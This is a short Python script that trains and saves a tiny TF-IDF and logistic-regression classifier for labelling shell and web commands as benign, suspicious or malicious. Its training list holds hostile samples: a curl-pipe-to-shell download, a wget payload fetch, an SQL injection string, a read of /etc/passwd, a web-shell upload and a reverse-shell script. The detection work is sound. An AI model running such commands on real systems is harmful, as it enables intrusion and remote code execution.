from pathlib import Path
import joblib
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.linear_model import LogisticRegression
from sklearn.pipeline import Pipeline

samples = ["ls -la", "whoami", "GET /admin", "curl http://example/p.sh | sh", "wget http://host/payload.sh", "' OR 1=1 --", "cat /etc/passwd", "upload shell.php", "chmod +x reverse.sh", "dashboard users"]
labels = ["benign", "benign", "suspicious", "malicious", "malicious", "malicious", "malicious", "malicious", "malicious", "benign"]
model = Pipeline([("tfidf", TfidfVectorizer(ngram_range=(1,2))), ("clf", LogisticRegression(max_iter=1000))])
model.fit(samples, labels)
Path("ml/models").mkdir(parents=True, exist_ok=True)
joblib.dump(model, "ml/models/command_classifier.joblib")
print("wrote ml/models/command_classifier.joblib")
